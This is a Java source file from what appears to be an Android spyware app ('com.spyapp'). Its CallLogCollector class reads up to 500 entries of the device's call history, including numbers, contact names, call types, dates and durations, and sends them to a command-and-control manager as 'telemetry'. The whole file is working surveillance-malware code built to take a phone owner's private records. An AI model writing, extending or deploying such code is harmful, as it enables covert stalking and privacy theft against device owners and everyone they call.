package com.spyapp.collector;

import android.Manifest;
import android.content.Context;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.provider.CallLog;
import android.util.Log;
import androidx.core.app.ActivityCompat;
import com.spyapp.crypto.C2Manager;
import org.json.JSONArray;
import org.json.JSONObject;

/**
 * Call Log Collector
 * Harvests complete call history (incoming, outgoing, missed)
 */
public class CallLogCollector {
    
    private static final String TAG = "CallLogCollector";
    private final Context context;
    private final C2Manager c2Manager;
    
    public CallLogCollector(Context context, C2Manager c2Manager) {
        this.context = context;
        this.c2Manager = c2Manager;
    }
    
    /**
     * Collects call log history
     */
    public void collect() {
        if (!checkPermissions()) {
            Log.w(TAG, "Call log permissions not granted");
            return;
        }
        
        try {
            JSONArray callsArray = new JSONArray();
            
            String[] projection = new String[] {
                CallLog.Calls._ID,
                CallLog.Calls.NUMBER,
                CallLog.Calls.CACHED_NAME,
                CallLog.Calls.TYPE,
                CallLog.Calls.DATE,
                CallLog.Calls.DURATION
            };
            
            Cursor cursor = context.getContentResolver().query(
                CallLog.Calls.CONTENT_URI,
                projection,
                null,
                null,
                CallLog.Calls.DATE + " DESC LIMIT 500"
            );
            
            if (cursor != null && cursor.moveToFirst()) {
                do {
                    JSONObject call = new JSONObject();
                    call.put("id", cursor.getString(0));
                    call.put("number", cursor.getString(1));
                    call.put("name", cursor.getString(2));
                    call.put("type", getCallType(cursor.getInt(3)));
                    call.put("date", cursor.getLong(4));
                    call.put("duration", cursor.getInt(5));
                    
                    callsArray.put(call);
                } while (cursor.moveToNext());
                
                cursor.close();
            }
            
            JSONObject json = new JSONObject();
            json.put("calls", callsArray);
            json.put("count", callsArray.length());
            
            c2Manager.sendTelemetry("calllog", json);
            Log.d(TAG, "Call log transmitted: " + callsArray.length());
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to collect call log", e);
        }
    }
    
    private String getCallType(int type) {
        switch (type) {
            case CallLog.Calls.INCOMING_TYPE: return "INCOMING";
            case CallLog.Calls.OUTGOING_TYPE: return "OUTGOING";
            case CallLog.Calls.MISSED_TYPE: return "MISSED";
            case CallLog.Calls.VOICEMAIL_TYPE: return "VOICEMAIL";
            case CallLog.Calls.REJECTED_TYPE: return "REJECTED";
            case CallLog.Calls.BLOCKED_TYPE: return "BLOCKED";
            default: return "UNKNOWN";
        }
    }
    
    private boolean checkPermissions() {
        return ActivityCompat.checkSelfPermission(context, Manifest.permission.READ_CALL_LOG) 
               == PackageManager.PERMISSION_GRANTED;
    }
}
